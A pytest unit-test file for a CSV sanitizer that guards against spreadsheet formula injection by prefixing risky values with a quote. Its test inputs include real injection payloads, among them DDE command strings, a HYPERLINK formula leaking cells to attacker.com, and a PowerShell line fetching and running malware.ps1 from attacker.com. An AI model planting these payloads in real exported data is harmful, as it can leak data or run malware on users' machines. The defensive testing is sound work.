"""Unit tests for CSV sanitizer."""

import pytest

from core.helper.csv_sanitizer import CSVSanitizer


class TestCSVSanitizer:
    """Test cases for CSV sanitization to prevent formula injection attacks."""

    @pytest.mark.parametrize(
        "value",
        [
            "=cmd|'/c calc'!A0",
            "=cmd|'/c notepad'!A0",
            "=SUM(A1:A10)",
            "=1+1",
            "=@SUM(1+1)",
            "=1+1+cmd|'/c calc'",
            '=HYPERLINK("http://attacker.com?leak="&A1&A2,"Click here")',
            "=SUM(A1)\nLine 2",
            "+1+1+cmd|'/c calc",
            "+123",
            "+cmd|'/c calc'!A0",
            "+cmd|'/c powershell IEX(wget attacker.com/malware.ps1)'",
            "-2+3+cmd|'/c calc",
            "-2+3+cmd|'/c calc'",
            "-456",
            "-cmd|'/c notepad",
            "@SUM(1+1)*cmd|'/c calc",
            "@SUM(1+1)*cmd|'/c calc'",
            "@AVERAGE(1,2,3)",
            "\t=1+1",
            "\tcalc",
            "\t  ",
            "\r=1+1",
            "\rcmd",
            # Formula characters hidden behind leading whitespace/newlines
            "\n=1+1",
            "\n=SUM(A1)",
            "  =1+1",
            " \t+cmd",
        ],
    )
    def test_formula_is_prefixed_with_a_quote(self, value: str) -> None:
        assert CSVSanitizer.sanitize_value(value) == f"'{value}"

    @pytest.mark.parametrize(
        "value",
        [
            "Hello World",
            "123",
            "test@example.com",
            "Normal text",
            "Question: How are you?",
            # Formula characters after the first position
            "A = B + C",
            "Price: $10 + $20",
            "Email: user@domain.com",
            "Line 1\nLine 2\nLine 3",
            "",
            "   ",
            "\n\n",
        ],
    )
    def test_safe_text_is_unchanged(self, value: str) -> None:
        assert CSVSanitizer.sanitize_value(value) == value

    @pytest.mark.parametrize(
        ("value", "expected"),
        [
            (None, ""),
            (123, "123"),
            (456.789, "456.789"),
            (0, "0"),
            # Negative numbers start with "-"
            (-123, "'-123"),
            (True, "True"),
            (False, "False"),
        ],
    )
    def test_other_types_are_converted_to_text(self, value: float | None, expected: str) -> None:
        assert CSVSanitizer.sanitize_value(value) == expected

    def test_sanitize_dict_with_specific_fields(self) -> None:
        """Test sanitizing specific fields in a dictionary."""
        data = {
            "question": "=1+1",
            "answer": "+cmd|'/c calc",
            "safe_field": "Normal text",
            "id": "12345",
        }
        sanitized = CSVSanitizer.sanitize_dict(data, ["question", "answer"])

        assert sanitized["question"] == "'=1+1"
        assert sanitized["answer"] == "'+cmd|'/c calc"
        assert sanitized["safe_field"] == "Normal text"
        assert sanitized["id"] == "12345"

    def test_sanitize_dict_all_string_fields(self) -> None:
        """Test sanitizing all string fields when no field list provided."""
        data = {
            "question": "=1+1",
            "answer": "+calc",
            "id": 123,  # Not a string, should be ignored
        }
        sanitized = CSVSanitizer.sanitize_dict(data, None)

        assert sanitized["question"] == "'=1+1"
        assert sanitized["answer"] == "'+calc"
        assert sanitized["id"] == 123  # Unchanged

    def test_sanitize_dict_with_missing_fields(self) -> None:
        """Test that missing fields in dict don't cause errors."""
        data = {"question": "=1+1"}
        sanitized = CSVSanitizer.sanitize_dict(data, ["question", "nonexistent_field"])

        assert sanitized["question"] == "'=1+1"
        assert "nonexistent_field" not in sanitized

    def test_sanitize_dict_creates_copy(self) -> None:
        """Test that sanitize_dict creates a copy and doesn't modify original."""
        original = {"question": "=1+1", "answer": "Normal"}
        sanitized = CSVSanitizer.sanitize_dict(original, ["question"])

        assert original["question"] == "=1+1"  # Original unchanged
        assert sanitized["question"] == "'=1+1"  # Copy sanitized
